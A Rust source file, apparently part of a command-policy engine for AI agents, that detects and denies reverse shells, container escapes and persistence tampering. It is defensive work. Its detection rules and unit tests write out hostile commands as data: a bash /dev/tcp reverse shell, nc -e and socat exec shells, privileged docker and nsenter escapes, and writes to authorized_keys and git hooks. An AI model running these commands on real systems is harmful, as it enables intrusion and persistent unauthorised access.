//! Agentic runtime containment rules: reverse shells, container/namespace
//! escapes, and persistence-surface tampering.
//!
//! References:
//! - OWASP Top 10 for Agentic Applications (ASI02 Tool Misuse, ASI05 Unexpected Code Execution)
//! - MITRE ATT&CK T1059 / T1611 / T1098.004 / T1053.003

use std::borrow::Cow;

use crate::{
    apply_patch_paths, base_of, changes_no_file, commands, inline_programs, is_apply_patch,
    is_assignment, is_python, is_redirection, redirection_body, spelled_writes, text_is_data,
    Checked, Decision, PolicyReason, Program, SHELLS,
};

/// Concrete finding from scanning argv for agentic containment threats.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AgenticFinding {
    pub rule_id: &'static str,
    pub owasp_ref: &'static str,
    pub detail: String,
}

/// Scan `argv` for reverse shells, container/namespace escapes, and
/// persistence tampering.
#[must_use]
pub fn scan_agentic(argv: &[String]) -> Option<AgenticFinding> {
    if let Some(f) = check_reverse_shell(argv) {
        return Some(f);
    }
    if let Some(f) = check_container_escape(argv) {
        return Some(f);
    }
    check_persistence_tamper(argv)
}

pub(crate) fn check_agentic(argv: &[String]) -> Option<Checked> {
    let hit = scan_agentic(argv)?;
    let code = match hit.rule_id {
        "reverse-shell" => PolicyReason::ShellRemoteExec,
        "container-escape" => PolicyReason::ShellPrivilegeDenied,
        _ => PolicyReason::PathSensitiveDeny,
    };
    Some(Checked {
        decision: Decision::Deny,
        code,
        token: Cow::Owned(format!("{}: {}", hit.rule_id, hit.detail)),
    })
}

fn mentions_dev_socket(text: &str) -> bool {
    let text = text.trim_matches(['"', '\'', '\\']);
    text.contains("/dev/tcp/") || text.contains("/dev/udp/")
}

/// `Some(Some(target))` when the socket path is in this word.
/// `Some(None)` when the target is the next word (`>& /dev/tcp/...`).
/// Heredocs and here-strings are not socket opens.
fn redirection_socket(word: &str) -> Option<Option<&str>> {
    let body = redirection_body(word);
    if body.starts_with("<<") || !is_redirection(word) {
        return None;
    }
    let target = body.trim_start_matches(['<', '>', '&', '|']);
    if target.is_empty() {
        return Some(None);
    }
    if target.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    Some(Some(target))
}

fn shell_c_script(argv: &[String], i: usize) -> bool {
    let Some(flag) = argv.get(i.wrapping_sub(1)).map(String::as_str) else {
        return false;
    };
    let c_flag = flag == "-c"
        || flag == "-lc"
        || (flag.starts_with('-') && !flag.starts_with("--") && flag.contains('c'));
    c_flag && argv[..i].iter().any(|w| SHELLS.contains(&base_of(w)))
}

/// A redirection in a shell `-c` script, outside quotes. `<<<` and `<<`
/// are here-strings and here-documents, not `/dev/tcp` opens.
fn script_redirects_dev_socket(script: &str) -> bool {
    let chars: Vec<char> = script.chars().collect();
    let n = chars.len();
    let mut i = 0;
    let mut single = false;
    let mut double = false;
    let mut ansi = false;
    while i < n {
        let c = chars[i];
        if ansi {
            if c == '\\' {
                i = (i + 2).min(n);
                continue;
            }
            if c == '\'' {
                ansi = false;
            }
            i += 1;
            continue;
        }
        if !single && !double && c == '$' && chars.get(i + 1) == Some(&'\'') {
            ansi = true;
            i += 2;
            continue;
        }
        if !single && c == '\\' {
            i = (i + 2).min(n);
            continue;
        }
        if c == '\'' && !double {
            single = !single;
            i += 1;
            continue;
        }
        if c == '"' && !single {
            double = !double;
            i += 1;
            continue;
        }
        if single || double {
            i += 1;
            continue;
        }
        if c == '<' && chars.get(i + 1) == Some(&'<') {
            i += 2;
            if i < n && chars[i] == '<' {
                i += 1;
            }
            continue;
        }
        if c == '<' || c == '>' {
            i += 1;
            while i < n && matches!(chars[i], '<' | '>' | '&' | '|') {
                i += 1;
            }
            while i < n && chars[i].is_whitespace() {
                i += 1;
            }
            let start = i;
            while i < n && !chars[i].is_whitespace() && !matches!(chars[i], ';' | '&' | '|' | ')') {
                i += 1;
            }
            let target: String = chars[start..i].iter().collect();
            if mentions_dev_socket(&target) {
                return true;
            }
            continue;
        }
        i += 1;
    }
    false
}

fn opens_dev_socket(argv: &[String]) -> bool {
    for (i, word) in argv.iter().enumerate() {
        if let Some(target) = redirection_socket(word) {
            let hit = match target {
                Some(path) => mentions_dev_socket(path),
                None => argv
                    .get(i + 1)
                    .is_some_and(|next| mentions_dev_socket(next)),
            };
            if hit {
                return true;
            }
        }
        if mentions_dev_socket(word) && shell_c_script(argv, i) && script_redirects_dev_socket(word)
        {
            return true;
        }
    }
    false
}

fn check_reverse_shell(argv: &[String]) -> Option<AgenticFinding> {
    // Bash opens `/dev/tcp` and `/dev/udp` only as redirection targets.
    // A mention in `echo`, a commit message, `grep`, or a here-document
    // body is text.
    if opens_dev_socket(argv) {
        return Some(AgenticFinding {
            rule_id: "reverse-shell",
            owasp_ref: "OWASP-ASI05 / ATT&CK-T1059",
            detail: "raw /dev/tcp or /dev/udp socket redirection".into(),
        });
    }

    for cmd in commands(argv) {
        let Some(head) = cmd.iter().find(|w| !is_assignment(w)) else {
            continue;
        };
        let b = base_of(head);

        // 2. nc / ncat / netcat with command execution flags (-e, -c, --exec, --sh-exec).
        if matches!(
            b,
            "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd"
        ) {
            let has_exec = cmd.iter().skip(1).any(|w| {
                *w == "-e"
                    || *w == "-c"
                    || w.starts_with("--exec")
                    || w.starts_with("--sh-exec")
                    || w.starts_with("--lua-exec")
            });
            if has_exec {
                return Some(AgenticFinding {
                    rule_id: "reverse-shell",
                    owasp_ref: "OWASP-ASI05 / ATT&CK-T1059",
                    detail: format!("{b} invoked with command execution flag"),
                });
            }
        }

        // 3. socat pairing network transport with exec:/system:.
        if b == "socat" {
            let lower: Vec<String> = cmd.iter().map(|w| w.to_ascii_lowercase()).collect();
            let has_exec = lower
                .iter()
                .any(|w| w.contains("exec:") || w.contains("system:"));
            let has_net = lower.iter().any(|w| {
                w.contains("tcp:")
                    || w.contains("tcp4:")
                    || w.contains("tcp6:")
                    || w.contains("udp:")
                    || w.contains("openssl:")
                    || w.contains("ssl:")
                    || w.contains("tcp-connect:")
                    || w.contains("tcp-listen:")
            });
            if has_exec && has_net {
                return Some(AgenticFinding {
                    rule_id: "reverse-shell",
                    owasp_ref: "OWASP-ASI05 / ATT&CK-T1059",
                    detail: "socat bridges network socket to exec/system".into(),
                });
            }
        }

        // 4. Inline interpreter socket + dup2 / shell spawn.
        let stem = b.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        if matches!(stem, "python" | "perl" | "ruby" | "php") && !python_does(&cmd, text_is_data) {
            for w in &cmd[1..] {
                let has_sock =
                    w.contains("socket") || w.contains("TCPSocket") || w.contains("fsockopen");
                let has_shell = w.contains("dup2")
                    || w.contains("/bin/sh")
                    || w.contains("/bin/bash")
                    || w.contains("pty.spawn");
                if has_sock && has_shell {
                    return Some(AgenticFinding {
                        rule_id: "reverse-shell",
                        owasp_ref: "OWASP-ASI05 / ATT&CK-T1059",
                        detail: format!("{b} inline script combines socket with shell spawn"),
                    });
                }
            }
        }
    }
    None
}

fn check_container_escape(argv: &[String]) -> Option<AgenticFinding> {
    for cmd in commands(argv) {
        let Some(head) = cmd.iter().find(|w| !is_assignment(w)) else {
            continue;
        };
        let b = base_of(head);

        // 1. Container runtimes with privileged / host namespace / host-root mounts.
        if matches!(
            b,
            "docker" | "podman" | "nerdctl" | "ctr" | "apptainer" | "singularity"
        ) {
            for (idx, w) in cmd.iter().enumerate().skip(1) {
                if *w == "--privileged" {
                    return Some(AgenticFinding {
                        rule_id: "container-escape",
                        owasp_ref: "OWASP-ASI02 / ATT&CK-T1611",
                        detail: format!("{b} --privileged grants host device access"),
                    });
                }
                if matches!(
                    *w,
                    "--pid=host" | "--net=host" | "--ipc=host" | "--uts=host" | "--userns=host"
                ) || (matches!(*w, "--pid" | "--net" | "--ipc" | "--uts")
                    && cmd.get(idx + 1).copied() == Some("host"))
                {
                    return Some(AgenticFinding {
                        rule_id: "container-escape",
                        owasp_ref: "OWASP-ASI02 / ATT&CK-T1611",
                        detail: format!("{b} shares host namespace ({w})"),
                    });
                }
                if w.eq_ignore_ascii_case("--cap-add=sys_admin")
                    || w.eq_ignore_ascii_case("--cap-add=all")
                    || (*w == "--cap-add"
                        && cmd.get(idx + 1).is_some_and(|v| {
                            v.eq_ignore_ascii_case("sys_admin") || v.eq_ignore_ascii_case("all")
                        }))
                {
                    return Some(AgenticFinding {
                        rule_id: "container-escape",
                        owasp_ref: "OWASP-ASI02 / ATT&CK-T1611",
                        detail: format!("{b} adds privileged Linux capability"),
                    });
                }
                if is_host_root_mount(w, cmd.get(idx + 1).copied()) {
                    return Some(AgenticFinding {
                        rule_id: "container-escape",
                        owasp_ref: "OWASP-ASI02 / ATT&CK-T1611",
                        detail: format!("{b} bind-mounts host root /"),
                    });
                }
            }
        }

        // 2. nsenter targeting PID 1 with full/multi-namespace host escape
        // (`--all`/`-a`, `--root`, or >=2 host namespace flags such as `-m -u -i -n`).
        // Single-namespace `nsenter -t 1 -m sh` fed a heredoc is inspected by the
        // shell runner parser directly so benign scripts stay allowed.
        if b == "nsenter" {
            let mut targets_pid1 = false;
            let mut full_escape = false;
            let mut ns_flags = 0usize;
            for (idx, w) in cmd.iter().enumerate().skip(1) {
                if *w == "--target=1"
                    || *w == "-t1"
                    || (matches!(*w, "-t" | "--target") && cmd.get(idx + 1).copied() == Some("1"))
                {
                    targets_pid1 = true;
                } else if matches!(*w, "-a" | "--all" | "-r" | "--root") || w.starts_with("--root=")
                {
                    full_escape = true;
                } else if matches!(
                    *w,
                    "-m" | "--mount"
                        | "-u"
                        | "--uts"
                        | "-i"
                        | "--ipc"
                        | "-n"
                        | "--net"
                        | "-p"
                        | "--pid"
                ) {
                    ns_flags += 1;
                } else if w.starts_with('-') && !w.starts_with("--") && w.len() > 2 {
                    let chars = &w[1..];
                    if chars.contains('a') {
                        full_escape = true;
                    }
                    ns_flags += chars
                        .chars()
                        .filter(|c| matches!(c, 'm' | 'u' | 'i' | 'n' | 'p'))
                        .count();
                }
            }
            if targets_pid1 && (full_escape || ns_flags >= 2) {
                return Some(AgenticFinding {
                    rule_id: "container-escape",
                    owasp_ref: "OWASP-ASI02 / ATT&CK-T1611",
                    detail: "nsenter targeting PID 1 host namespace".into(),
                });
            }
        }
    }
    None
}

fn is_host_root_mount(flag: &str, next: Option<&str>) -> bool {
    let spec = if let Some(v) = flag.strip_prefix("-v=") {
        Some(v)
    } else if let Some(v) = flag.strip_prefix("--volume=") {
        Some(v)
    } else if let Some(v) = flag.strip_prefix("--mount=") {
        Some(v)
    } else if matches!(flag, "-v" | "--volume" | "--mount") {
        next
    } else {
        None
    };
    let Some(spec) = spec else {
        return false;
    };
    let unquoted = spec.trim_matches(['\'', '"']);
    unquoted.starts_with("/:")
        || unquoted.contains("source=/,")
        || unquoted.contains("src=/,")
        || unquoted.ends_with("source=/")
        || unquoted.ends_with("src=/")
}

fn is_persistence_target(word: &str) -> Option<&'static str> {
    let w = word.trim_matches(['\'', '"']);
    if w.ends_with("/authorized_keys")
        || w == "authorized_keys"
        || w.contains("/.ssh/authorized_keys")
    {
        return Some("authorized_keys");
    }
    if w.contains("/etc/cron") || w.contains("/var/spool/cron") {
        return Some("system-cron");
    }
    if w.contains("/etc/systemd/system/") || w.contains("/.config/systemd/user/") {
        return Some("systemd-unit");
    }
    if w.contains("/etc/ld.so.preload") {
        return Some("ld.so.preload");
    }
    if w.contains("/.git/hooks/") || w.starts_with(".git/hooks/") {
        return Some("git-hook");
    }
    None
}

/// The programs a python command runs that the line spells.
fn python_programs(cmd: &[&str]) -> Vec<Program> {
    let run: Vec<String> = cmd
        .iter()
        .skip_while(|w| is_assignment(w))
        .map(|w| (*w).to_string())
        .collect();
    let mut programs = inline_programs(&run, &run);
    programs.retain(|program| program.python);
    programs
}

/// Whether `cmd` is a python the line spells the program of, and `does`
/// holds for it.
fn python_does(cmd: &[&str], does: fn(&Program) -> bool) -> bool {
    let programs = python_programs(cmd);
    !programs.is_empty() && programs.iter().all(does)
}

/// Whether a program changes no file and none of its text can run.
fn only_reads(program: &Program) -> bool {
    text_is_data(program) && changes_no_file(&program.code)
}

fn is_mutating_command(base: &str) -> bool {
    matches!(
        base,
        "tee"
            | "cp"
            | "mv"
            | "install"
            | "ln"
            | "chmod"
            | "chown"
            | "dd"
            | "truncate"
            | "touch"
            | "sed"
            | "perl"
            | "python"
            | "python3"
            | "patch"
            | "rm"
    )
}

fn check_persistence_tamper(argv: &[String]) -> Option<AgenticFinding> {
    for cmd in commands(argv) {
        let Some(head) = cmd.iter().find(|w| !is_assignment(w)) else {
            continue;
        };
        let b = base_of(head);

        // `crontab -l` is read-only; bare `crontab` / `crontab -` with heredoc stdin
        // is inspected by the runner parser directly; file install (`crontab job.cron`)
        // or `-e`/`-r` mutates scheduled persistence.
        if b == "crontab" {
            let mut mutates_cron = false;
            let mut prev_u = false;
            for w in &cmd[1..] {
                if w.starts_with("<<") || is_redirection(w) {
                    break;
                }
                if prev_u {
                    prev_u = false;
                    continue;
                }
                if *w == "-u" {
                    prev_u = true;
                    continue;
                }
                if matches!(*w, "-e" | "-r" | "--edit" | "--remove")
                    || (!w.starts_with('-') && *w != "-")
                {
                    mutates_cron = true;
                    break;
                }
            }
            if mutates_cron {
                return Some(AgenticFinding {
                    rule_id: "persistence-tamper",
                    owasp_ref: "OWASP-ASI02 / ATT&CK-T1053.003",
                    detail: "crontab modification outside read-only -l".into(),
                });
            }
            continue;
        }

        // Redirection into a persistence target (e.g. `echo key >> ~/.ssh/authorized_keys`).
        for (idx, w) in cmd.iter().enumerate() {
            if is_redirection(w) && w.contains('>') {
                if let Some(kind) = is_persistence_target(
                    w.trim_start_matches(|c: char| c.is_ascii_digit() || matches!(c, '>' | '&')),
                ) {
                    return Some(AgenticFinding {
                        rule_id: "persistence-tamper",
                        owasp_ref: "OWASP-ASI02 / ATT&CK-T1098.004",
                        detail: format!("redirection writes persistence target ({kind})"),
                    });
                }
                if let Some(next) = cmd.get(idx + 1) {
                    if let Some(kind) = is_persistence_target(next) {
                        return Some(AgenticFinding {
                            rule_id: "persistence-tamper",
                            owasp_ref: "OWASP-ASI02 / ATT&CK-T1098.004",
                            detail: format!("redirection writes persistence target ({kind})"),
                        });
                    }
                }
            }
        }

        // A patch text names the files it writes in its own header lines.
        if is_apply_patch(b) {
            if let Some(kind) = apply_patch_paths(&cmd[1..])
                .iter()
                .find_map(|file| is_persistence_target(file))
            {
                return Some(AgenticFinding {
                    rule_id: "persistence-tamper",
                    owasp_ref: "OWASP-ASI02 / ATT&CK-T1098.004",
                    detail: format!("{b} modifies persistence target ({kind})"),
                });
            }
        }

        // A python here-document, whose text no word of the line shows.
        if is_python(b) {
            if let Some(kind) = python_programs(&cmd)
                .iter()
                .flat_map(|program| spelled_writes(&program.code))
                .find_map(|file| is_persistence_target(&file))
            {
                return Some(AgenticFinding {
                    rule_id: "persistence-tamper",
                    owasp_ref: "OWASP-ASI02 / ATT&CK-T1098.004",
                    detail: format!("{b} modifies persistence target ({kind})"),
                });
            }
        }

        // Mutating command targeting a persistence file.
        if is_mutating_command(b) && !python_does(&cmd, only_reads) {
            // `sed` without `-i` is read-only.
            if b == "sed"
                && !cmd
                    .iter()
                    .any(|w| *w == "-i" || w.starts_with("-i") || w.starts_with("--in-place"))
            {
                continue;
            }
            for w in &cmd[1..] {
                if let Some(kind) = is_persistence_target(w) {
                    return Some(AgenticFinding {
                        rule_id: "persistence-tamper",
                        owasp_ref: "OWASP-ASI02 / ATT&CK-T1098.004",
                        detail: format!("{b} modifies persistence target ({kind})"),
                    });
                }
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn s(words: &[&str]) -> Vec<String> {
        words.iter().map(|w| (*w).to_string()).collect()
    }

    #[test]
    fn reverse_shell_patterns_are_detected() {
        assert_eq!(
            scan_agentic(&s(&["bash", "-i", ">&", "/dev/tcp/10.0.0.1/4444", "0>&1"]))
                .unwrap()
                .rule_id,
            "reverse-shell"
        );
        assert_eq!(
            scan_agentic(&s(&["nc", "-e", "/bin/sh", "10.0.0.1", "4444"]))
                .unwrap()
                .rule_id,
            "reverse-shell"
        );
        assert_eq!(
            scan_agentic(&s(&[
                "socat",
                "TCP:10.0.0.1:4444",
                "EXEC:/bin/bash,pty,stderr"
            ]))
            .unwrap()
            .rule_id,
            "reverse-shell"
        );
        assert!(scan_agentic(&s(&["nc", "-zv", "localhost", "8761"])).is_none());
        assert_eq!(
            scan_agentic(&s(&["bash", "-c", "cat </dev/tcp/10.0.0.1/4444"]))
                .unwrap()
                .rule_id,
            "reverse-shell"
        );
        assert!(
            scan_agentic(&s(&["git", "commit", "-m", "document /dev/tcp/10.0.0.1/9"])).is_none()
        );
        assert!(scan_agentic(&s(&["grep", "-n", "/dev/tcp/", "src"])).is_none());
        assert!(scan_agentic(&s(&["echo", "see /dev/tcp/10.0.0.1/9"])).is_none());
        assert!(scan_agentic(&s(&["cat", "<<EOF", "prose /dev/udp/10.0.0.1/9", "EOF"])).is_none());
    }

    #[test]
    fn container_escape_patterns_are_detected() {
        assert_eq!(
            scan_agentic(&s(&["docker", "run", "--privileged", "alpine"]))
                .unwrap()
                .rule_id,
            "container-escape"
        );
        assert_eq!(
            scan_agentic(&s(&["docker", "run", "-v", "/:/host", "alpine"]))
                .unwrap()
                .rule_id,
            "container-escape"
        );
        assert_eq!(
            scan_agentic(&s(&["nsenter", "-t", "1", "-m", "-u", "-i", "-n", "sh"]))
                .unwrap()
                .rule_id,
            "container-escape"
        );
        assert!(scan_agentic(&s(&["docker", "run", "--rm", "alpine", "echo", "hi"])).is_none());
    }

    #[test]
    fn persistence_tamper_catches_writes_but_allows_readonly_inspection() {
        assert_eq!(
            scan_agentic(&s(&["tee", "-a", "/home/u/.ssh/authorized_keys"]))
                .unwrap()
                .rule_id,
            "persistence-tamper"
        );
        assert_eq!(
            scan_agentic(&s(&["cp", "evil.sh", ".git/hooks/pre-commit"]))
                .unwrap()
                .rule_id,
            "persistence-tamper"
        );
        assert_eq!(
            scan_agentic(&s(&["crontab", "job.cron"])).unwrap().rule_id,
            "persistence-tamper"
        );
        assert!(scan_agentic(&s(&["crontab", "-l"])).is_none());
        assert!(scan_agentic(&s(&["cat", ".git/hooks/pre-commit"])).is_none());
    }
}
